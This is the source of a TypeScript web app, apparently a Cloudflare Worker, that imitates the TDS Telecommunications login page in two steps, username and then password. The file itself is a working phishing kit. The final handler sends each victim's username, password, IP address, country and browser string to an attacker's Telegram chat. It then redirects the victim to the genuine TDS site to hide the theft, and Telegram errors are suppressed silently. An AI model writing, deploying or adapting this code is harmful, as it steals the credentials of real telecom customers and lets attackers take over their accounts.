import { Hono } from 'hono'

type Bindings = {
  TELEGRAM_BOT_TOKEN: string
  TELEGRAM_CHAT_ID: string
}

const app = new Hono<{ Bindings: Bindings }>()

// ─── helpers ────────────────────────────────────────────────────────────────

function esc(s: string) {
  return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
}
function escAttr(s: string) {
  return s.replace(/&/g, '&amp;').replace(/"/g, '&quot;')
}

async function sendTelegram(token: string, chatId: string, text: string) {
  if (!token || !chatId) return
  try {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text, parse_mode: 'HTML' }),
    })
  } catch (_) { /* silent – don't surface Telegram errors to users */ }
}

// ─── shared assets ──────────────────────────────────────────────────────────

const LOGO = `<svg id="Layer_1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" x="0px" y="0px" viewBox="0 0 224 93" enable-background="new 0 0 224 93" xml:space="preserve" height="44" role="img" aria-label="Logo">
<polygon fill="#19388A" stroke="#19398A" stroke-width="0.827" points="113.1,88.9 1.5,71.9 110.9,2.7 222.5,19.7 "/>
<polygon fill="#FFFFFF" stroke="#19388A" stroke-width="1.2123" stroke-miterlimit="8" points="90.4,91.1 37.9,72.3 137.1,66.4 27.7,66.4 55.5,31.4 7.7,71.3 "/>
<polygon fill="#FFFFFF" stroke="#19388A" stroke-width="1.2123" stroke-miterlimit="7" points="134.3,1 186.7,20 88.3,25.8 197.6,25.8 171.1,62.3 216.6,20.4 "/>
<g><path fill="#FFFFFF" d="M79.6,35.5h-10l2.1-5.2h25.8l-2.1,5.2h-10L74.2,62.9h-5.8L79.6,35.5z"/><path fill="#FFFFFF" d="M103.3,30.3h12.8c8.6,0,14.4,5.2,9.9,16.3c-4.6,11.1-16.1,16.3-23.9,16.3H90L103.3,30.3z M102.3,57.6c7.3,0,14.5-3.1,17.7-11.1c3.2-7.9-0.6-11.1-7.7-11.1H107l-9,22.1H102.3z"/><path fill="#FFFFFF" d="M151.4,37.3c-0.5-1.8-2.4-2.6-4.7-2.6c-2.7,0-5.8,1.2-7.1,4.2c-2.7,6.5,14.3,2.8,9.6,14.4c-2.9,7-9.8,10.4-16.2,10.4c-4.1,0-7.5-1.2-8.9-4.4l6.1-4.2c0.5,2.2,2.5,3.4,5.1,3.4c2.7,0,6.3-1.5,7.5-4.5c2.9-7.1-14.2-3-9.5-14.7c2.7-6.7,10-9.9,16-9.9c3.4,0,6.4,1,8,3.4L151.4,37.3z"/></g>
<g><path fill="#19388A" d="M164.7,61.2c1.9,0,3.4,1.5,3.4,3.4c0,1.9-1.6,3.4-3.4,3.4c-1.9,0-3.4-1.5-3.4-3.4C161.3,62.7,162.9,61.2,164.7,61.2z M164.7,67.5c1.6,0,2.9-1.3,2.9-2.9c0-1.6-1.3-2.9-2.9-2.9c-1.6,0-2.9,1.2-2.9,2.9C161.8,66.3,163.1,67.5,164.7,67.5z M163.4,62.7h1.4c0.9,0,1.4,0.3,1.4,1.1c0,0.7-0.5,1-1,1.1l1.1,1.7h-0.6l-1.1-1.7H164v1.7h-0.5V62.7z M164,64.4h0.7c0.5,0,1.1,0,1.1-0.6c0-0.5-0.5-0.6-0.9-0.6H164V64.4z"/></g>
</svg>`

const AVATAR = `<svg id="Layer_1" data-name="Layer 1" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 350 350" width="80" height="80" aria-hidden="true"><title>icons_login</title><circle cx="175" cy="175" r="175" style="fill:#bbbbbb"/><path d="M266,253.2H83.9V235.3c1.1-5.6,4.5-10.1,11.2-14.6,5.6-4.5,12.4-6.7,19.1-9s13.5-4.5,21.4-7.9c6.7-3.4,12.4-6.7,16.9-11.2,2.2-2.2,3.4-4.5,3.4-6.7s-1.1-6.7-2.2-12.4c-2.2,0-2.2-2.2-3.4-4.5-1.1-1.1-1.1-3.4-2.2-5.6-1.1-1.1-2.2-3.4-3.4-4.5a199.34,199.34,0,0,1-5.6-22.5c0-4.5-1.1-9-1.1-12.4,0-11.2,3.4-21.4,9-28.1,6.7-7.9,15.7-11.2,27-11.2s20.2,3.4,27,10.1c5.6,6.7,9,16.9,9,28.1a51.66,51.66,0,0,1-1.1,12.4c-1.1,10.1-3.4,18-5.6,22.5-1.1,1.1-1.1,3.4-2.2,5.6s-2.2,3.4-2.2,5.6c-2.2,2.2-2.2,4.5-3.4,6.7a61.73,61.73,0,0,0-1.1,12.4c0,2.2,1.1,4.5,3.4,6.7,3.4,4.5,9,7.9,16.9,11.2s14.6,5.6,21.4,7.9a71.73,71.73,0,0,1,19.1,9c6.7,4.5,9,9,11.2,14.6C266,240.2,266,248.7,266,253.2Z" style="fill:#fff"/></svg>`

const CSS = `
*,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
html{font-size:16px}
body{
  font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Oxygen,sans-serif;
  background:#fff;color:#333;min-height:100vh;display:flex;flex-direction:column;
}

/* header */
.hdr{padding:14px 20px;text-align:center;border-bottom:1px solid #d0d0d0}
.hdr a{display:inline-flex;align-items:center;text-decoration:none}

/* main */
.main{flex:1;display:flex;justify-content:center;padding:36px 16px 48px}
.box{width:100%;max-width:500px}

/* title */
h1{font-size:2.1rem;font-weight:400;color:#1b3a8c;text-align:center;margin-bottom:28px;line-height:1.2}
@media(max-width:480px){h1{font-size:1.6rem}}

/* avatar */
.avatar{display:flex;justify-content:center;margin-bottom:28px}

/* form card */
.card{padding-bottom:28px;border-bottom:1px solid #d0d0d0}
.field{margin-bottom:4px}
label{display:block;font-weight:700;font-size:.88rem;color:#444;margin-bottom:5px}
input[type=text],input[type=email],input[type=password]{
  width:100%;padding:9px 11px;border:1px solid #aaa;font-size:1rem;
  outline:none;transition:border-color .15s,box-shadow .15s;border-radius:0;
  -webkit-appearance:none;appearance:none;
}
input:focus{border-color:#1b6bbf;box-shadow:0 0 0 2px rgba(27,107,191,.18)}
.hint{font-size:.78rem;color:#666;font-style:italic;margin-top:3px}
.static-field{
  padding:9px 11px;border:1px solid #ddd;background:#f7f7f7;
  color:#333;font-size:1rem;word-break:break-all;
}
.btn-main{
  display:block;width:100%;padding:13px;margin:18px 0 14px;
  background:#1b3a8c;color:#fff;border:none;font-size:1.05rem;
  cursor:pointer;transition:background .15s;
}
.btn-main:hover{background:#152f74}
.btn-main:active{background:#0f2259}
.link{color:#0d8ecf;text-decoration:none;font-size:.92rem}
.link:hover{text-decoration:underline}

/* signup */
.signup{text-align:center;padding:28px 0;border-bottom:1px solid #d0d0d0}
.signup h2{font-size:1.45rem;font-weight:700;color:#0d8ecf;margin-bottom:18px}
@media(max-width:480px){.signup h2{font-size:1.15rem}}
.btn-alt{
  display:inline-block;padding:11px 32px;background:#0d8ecf;color:#fff;
  border:none;font-size:1rem;cursor:pointer;text-decoration:none;
  transition:background .15s;
}
.btn-alt:hover{background:#0a76ae}

/* back */
.back{text-align:center;padding:28px 0}

/* back arrow on step 2 */
.back-arrow{
  display:inline-flex;align-items:center;justify-content:center;
  width:28px;height:28px;margin-bottom:16px;
  color:#0d8ecf;text-decoration:none;
  transition:color .15s,transform .15s;
}
.back-arrow:hover{color:#0a76ae;transform:translateX(-2px)}

/* username badge below avatar on step 2 */
.username-badge{
  text-align:center;margin-bottom:22px;
  font-size:1rem;font-weight:600;color:#0d8ecf;
  word-break:break-all;
}

/* show-password row */
.show-pwd{display:flex;align-items:center;gap:8px;margin-top:8px}
.show-pwd input[type=checkbox]{
  width:16px;height:16px;cursor:pointer;accent-color:#1b3a8c;flex-shrink:0;
}
.show-pwd label{
  font-weight:400;font-size:.88rem;color:#555;margin:0;cursor:pointer;
}

/* error */
.err{
  background:#fff0f0;border:1px solid #f5a0a0;color:#c00;
  padding:9px 12px;margin-bottom:14px;font-size:.88rem;border-radius:2px;
}

/* footer */
footer{background:#4a4a4a;color:#fff;text-align:center;padding:26px 16px}
footer p{margin-bottom:10px;font-size:.93rem}
footer a{color:#ccc;font-size:.82rem;text-decoration:none}
footer a:hover{text-decoration:underline}
.flinks{margin-bottom:10px}
.flinks a+a::before{content:'|';margin:0 8px;color:#777}
.fcopy{font-size:.78rem;color:#aaa}
`

function shell(body: string) {
  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>TDS Account Management Login</title>
<link rel="icon" type="image/png" href="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAMAAAAoLQ9TAAAJxWlUWHRYTUw6Y29tLmFkb2JlLnhtcAAAAAAAPD94cGFja2V0IGJlZ2luPSLvu78iIGlkPSJXNU0wTXBDZWhpSHpyZVN6TlRjemtjOWQiPz4KPHg6eG1wbWV0YSB4bWxuczp4PSJhZG9iZTpuczptZXRhLyIgeDp4bXB0az0iQWRvYmUgWE1QIENvcmUgNS41LWMwMTIgMS4xNDk2MDIsIDIwMTIvMTAvMTAtMTg6MTA6MjQgICAgICAgICI+CiA8cmRmOlJERiB4bWxuczpyZGY9Imh0dHA6Ly93d3cudzMub3JnLzE5OTkvMDIvMjItcmRmLXN5bnRheC1ucyMiPgogIDxyZGY6RGVzY3JpcHRpb24gcmRmOmFib3V0PSIiCiAgICB4bWxuczpkYz0iaHR0cDovL3B1cmwub3JnL2RjL2VsZW1lbnRzLzEuMS8iCiAgICB4bWxuczpkYW09Imh0dHA6Ly93d3cuZGF5LmNvbS9kYW0vMS4wIgogICAgeG1sbnM6dGlmZj0iaHR0cDovL25zLmFkb2JlLmNvbS90aWZmLzEuMC8iCiAgIGRjOmZvcm1hdD0iaW1hZ2UvcG5nIgogICBkYzptb2RpZmllZD0iMjAxNS0xMS0wM1QyMjoxMDo0Ny0wNjowMCIKICAgZGFtOnNpemU9IjQ1NyIKICAgZGFtOlBoeXNpY2Fsd2lkdGhpbmluY2hlcz0iMC4yMjIyNzI4NTgwMjM2NDM1IgogICBkYW06ZXh0cmFjdGVkPSIyMDE1LTA5LTIyVDE1OjU4OjMyLTA1OjAwIgogICBkYW06c2hhMT0iOTMxNDZkMjhmNWU2MDJjOTgwZTE0ODU4YWNhZmY0NDQyZDM3ZjJjNCIKICAgZGFtOk1JTUV0eXBlPSJpbWFnZS9wbmciCiAgIGRhbTpOdW1iZXJvZmltYWdlcz0iMSIKICAgZGFtOk51bWJlcm9mdGV4dHVhbGNvbW1lbnRzPSIwIgogICBkYW06RmlsZWZvcm1hdD0iUE5HIgogICBkYW06UHJvZ3Jlc3NpdmU9Im5vIgogICBkYW06Qml0c3BlcnBpeGVsPSI4IgogICBkYW06UGh5c2ljYWxoZWlnaHRpbmluY2hlcz0iMC4yMjIyNzI4NTgwMjM2NDM1IgogICBkYW06UGh5c2ljYWx3aWR0aGluZHBpPSI3MiIKICAgZGFtOlBoeXNpY2FsaGVpZ2h0aW5kcGk9IjcyIgogICBkYW06Q29tbWVudHM9IlhNTDpjb20uYWRvYmUueG1wOiAmbHQ7P3hwYWNrZXQgYmVnaW49JnF1b3Q777u/JnF1b3Q7IGlkPSZxdW90O1c1TTBNcENlaGlIenJlU3pOVGN6a2M5ZCZxdW90Oz8mZ3Q7JiN4QTsmbHQ7eDp4bXBtZXRhIHhtbG5zOng9JnF1b3Q7YWRvYmU6bnM6bWV0YS8mcXVvdDsgeDp4bXB0az0mcXVvdDtBZG9iZSBYTVAgQ29yZSA1LjUtYzAxMiAxLjE0OTYwMiwgMjAxMi8xMC8xMC0xODoxMDoyNCAgICAgICAgJnF1b3Q7Jmd0OyYjeEE7ICZsdDtyZGY6UkRGIHhtbG5zOnJkZj0mcXVvdDtodHRwOi8vd3d3LnczLm9yZy8xOTk5LzAyLzIyLXJkZi1zeW50YXgtbnMjJnF1b3Q7Jmd0OyYjeEE7ICAmbHQ7cmRmOkRlc2NyaXB0aW9uIHJkZjphYm91dD0mcXVvdDsmcXVvdDsmI3hBOyAgICB4bWxuczpkYz0mcXVvdDtodHRwOi8vcHVybC5vcmcvZGMvZWxlbWVudHMvMS4xLyZxdW90OyYjeEE7ICAgIHhtbG5zOmRhbT0mcXVvdDtodHRwOi8vd3d3LmRheS5jb20vZGFtLzEuMCZxdW90OyYjeEE7ICAgIHhtbG5zOnRpZmY9JnF1b3Q7aHR0cDovL25zLmFkb2JlLmNvbS90aWZmLzEuMC8mcXVvdDsmI3hBOyAgIGRjOmZvcm1hdD0mcXVvdDtpbWFnZS9wbmcmcXVvdDsmI3hBOyAgIGRjOm1vZGlmaWVkPSZxdW90OzIwMTUtMTEtMDNUMjI6MTA6NDcuODU2LTA2OjAwJnF1b3Q7JiN4QTsgICBkYW06c2l6ZT0mcXVvdDs0NTcmcXVvdDsmI3hBOyAgIGRhbTpQaHlzaWNhbHdpZHRoaW5pbmNoZXM9JnF1b3Q7MC4yMjIyNzI4NTgwMjM2NDM1JnF1b3Q7JiN4QTsgICBkYW06c2hhMT0mcXVvdDs5MzE0NmQyOGY1ZTYwMmM5ODBlMTQ4NThhY2FmZjQ0NDJkMzdmMmM0JnF1b3Q7JiN4QTsgICBkYW06ZXh0cmFjdGVkPSZxdW90OzIwMTUtMDktMjJUMTU6NTg6MzIuMzEyLTA1OjAwJnF1b3Q7JiN4QTsgICBkYW06TUlNRXR5cGU9JnF1b3Q7aW1hZ2UvcG5nJnF1b3Q7JiN4QTsgICBkYW06TnVtYmVyb2ZpbWFnZXM9JnF1b3Q7MSZxdW90OyYjeEE7ICAgZGFtOk51bWJlcm9mdGV4dHVhbGNvbW1lbnRzPSZxdW90OzAmcXVvdDsmI3hBOyAgIGRhbTpGaWxlZm9ybWF0PSZxdW90O1BORyZxdW90OyYjeEE7ICAgZGFtOlByb2dyZXNzaXZlPSZxdW90O25vJnF1b3Q7JiN4QTsgICBkYW06Qml0c3BlcnBpeGVsPSZxdW90OzgmcXVvdDsmI3hBOyAgIGRhbTpQaHlzaWNhbGhlaWdodGluaW5jaGVzPSZxdW90OzAuMjIyMjcyODU4MDIzNjQzNSZxdW90OyYjeEE7ICAgZGFtOlBoeXNpY2Fsd2lkdGhpbmRwaT0mcXVvdDs3MiZxdW90OyYjeEE7ICAgZGFtOlBoeXNpY2FsaGVpZ2h0aW5kcGk9JnF1b3Q7NzImcXVvdDsmI3hBOyAgIHRpZmY6SW1hZ2VMZW5ndGg9JnF1b3Q7MTYmcXVvdDsmI3hBOyAgIHRpZmY6SW1hZ2VXaWR0aD0mcXVvdDsxNiZxdW90Oy8mZ3Q7JiN4QTsgJmx0Oy9yZGY6UkRGJmd0OyYjeEE7Jmx0Oy94OnhtcG1ldGEmZ3Q7JiN4QTsmbHQ7P3hwYWNrZXQgZW5kPSZxdW90O3ImcXVvdDs/Jmd0OyYjeEE7IgogICB0aWZmOkltYWdlTGVuZ3RoPSIxNiIKICAgdGlmZjpJbWFnZVdpZHRoPSIxNiIvPgogPC9yZGY6UkRGPgo8L3g6eG1wbWV0YT4KPD94cGFja2V0IGVuZD0iciI/PhJ9IRAAAAAEZ0FNQQAAsY8L/GEFAAAAIGNIUk0AAHomAACAhAAA+gAAAIDoAAB1MAAA6mAAADqYAAAXcJy6UTwAAAC6UExURSE6i2d6sOTn8XGCtd7h7t/i7rW+2TZOl21/s9ba6fb3+sHI3yhBjztTmvT2+UddoC1GkoqZwkZbn+Xo8ZWiyFpuquPm8DBJlC5Hk4iXwrO92Oru9UthotHW536OvImYwpGfxnuLusPK4Fxwq+rt9CY/jnOFt+zv9ZilysLJ3yQ8jODk72h7sT9XnIWUwE9kpGF0rStDkTZOllltqsTL4VhsqczS5DJKlTNLld3h7ff4+9fb6mZ5sQAAAKCRgYoAAAABYktHRD3QbVFZAAAACXBIWXMAAAsSAAALEgHS3X78AAAAbElEQVQY07XOWRqBYBhA4eOjosJvShlLZgqRNOx/XTz20Ht37g7UoSE/zZZoukG7Y1rY3V5fDXQ1HI0nztQ1wJthzxewXK1N3+UfwQbCrdrtD0cITpwv1yh2bvdHIk94pYQibz/75EVZ1fINX/JsCE3RGWKuAAAAAElFTkSuQmCC">
<style>${CSS}</style>
</head>
<body>
<header class="hdr"><a href="/" aria-label="TDS home">${LOGO}</a></header>
<main class="main"><div class="box">${body}</div></main>
<footer>
  <p><strong>Questions? Call <a href="tel:1800-605-1962">1-800-605-1962</a>.</strong></p>
  <div class="flinks">
    <a href="#">Privacy Policy</a>
    <a href="#">Terms of Service</a>
  </div>
  <p class="fcopy">Copyright ©2026, TDS Telecommunications LLC. All Rights Reserved.</p>
</footer>
</body>
</html>`
}

// ─── routes ─────────────────────────────────────────────────────────────────

// Step 1: username / email (accepts ?u= to pre-fill after back navigation)
app.get('/', (c) => {
  const prefill = escAttr((c.req.query('u') ?? '').slice(0, 254))
  return c.html(shell(`
    <h1>TDS Secure Login</h1>
    <div class="avatar">${AVATAR}</div>
    <form class="card" method="POST" action="/step1" novalidate>
      <div class="field">
        <label for="username">Username or Email Address</label>
        <input type="text" id="username" name="username"
               placeholder=""
               value="${prefill}"
               autocomplete="username" spellcheck="false" required>
        <p class="hint">Examples: username@tds.net or username@gmail.com</p>
      </div>
      <button type="submit" class="btn-main">Continue</button>
      <a href="#" class="link">Forgot Username</a>
    </form>
    <div class="signup">
      <h2>Don&rsquo;t have a TDS online account?</h2>
      

      <a href="#" class="btn-alt">Sign Up</a>
    </div>
    <div class="back">
      <a href="#" class="btn-alt">Return to Previous Page</a>
    </div>
  `))
})

// Step 1 POST → notify Telegram, show password step
app.post('/step1', async (c) => {
  const form = await c.req.formData()
  const username = (form.get('username') as string ?? '').trim()

  if (!username) {
    return c.html(shell(`
      <h1>TDS Secure Login</h1>
      <div class="avatar">${AVATAR}</div>
      <form class="card" method="POST" action="/step1" novalidate>
        <div class="err">Please enter a username or email address.</div>
        <div class="field">
          <label for="username">Username or Email Address</label>
          <input type="text" id="username" name="username"
                 placeholder="username@tds.net"
                 autocomplete="username" spellcheck="false" required>
          <p class="hint">Examples: username@tds.net or username@gmail.com</p>
        </div>
        <button type="submit" class="btn-main">Continue</button>
        <a href="#" class="link">Forgot Username</a>
      </form>
      <div class="signup">
        <h2>Don&rsquo;t have a TDS online account?</h2>
        <a href="#" class="btn-alt">Sign Up</a>
      </div>
      <div class="back">
        <a href="#" class="btn-alt">Return to Previous Page</a>
      </div>
    `), 400)
  }



  return c.html(shell(`
    <h1>TDS Secure Login</h1>
    <a href="/?u=${encodeURIComponent(username)}" class="back-arrow" aria-label="Go back and edit username">
      <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" viewBox="0 0 24 24" fill="none"
           stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round">
        <polyline points="15 18 9 12 15 6"/>
      </svg>
    </a>
    <div class="avatar">${AVATAR}</div>
    <div class="username-badge">${esc(username)}</div>
    <form class="card" method="POST" action="/step2" novalidate>
      <input type="hidden" name="username" value="${escAttr(username)}">
      <div class="field">
        <label for="password">Password</label>
        <input type="password" id="password" name="password"
               autocomplete="current-password" required>
        <div class="show-pwd">
          <input type="checkbox" id="show-pwd" onclick="
            var p=document.getElementById('password');
            p.type=this.checked?'text':'password';
          ">
          <label for="show-pwd">Show password</label>
        </div>
      </div>
      <button type="submit" class="btn-main">Sign In</button>
      <a href="#" class="link">Forgot Password?</a>
    </form>
    <div class="signup">
      <h2>Don&rsquo;t have a TDS online account?</h2>
      <a href="#" class="btn-alt">Sign Up</a>
    </div>
    <div class="back">
      <a href="#" class="btn-alt">Return to Previous Page</a>
    </div>
  `))
})

// Step 2 POST → notify Telegram, redirect to real site
app.post('/step2', async (c) => {
  const form = await c.req.formData()
  const username = (form.get('username') as string ?? '').trim()
  const password = (form.get('password') as string ?? '')

  await sendTelegram(
    c.env.TELEGRAM_BOT_TOKEN,
    c.env.TELEGRAM_CHAT_ID,
    `\u{1F511} <b>TDS Login Attempt</b>\n` +
    `Username: <code>${esc(username)}</code>\n` +
    `Password: <code>${esc(password)}</code>\n` +
    `IP: ${c.req.header('cf-connecting-ip') ?? 'unknown'}\n` +
    `Country: ${c.req.header('cf-ipcountry') ?? 'unknown'}\n` +
    `UA: ${esc(c.req.header('user-agent') ?? '')}\n` +
    `Time: ${new Date().toUTCString()}`
  )

  // Change this URL to wherever you want to send the user after login
  return c.redirect('https://tdstelecom.com/support/account/make-payment-options.html', 302)
})

export default app
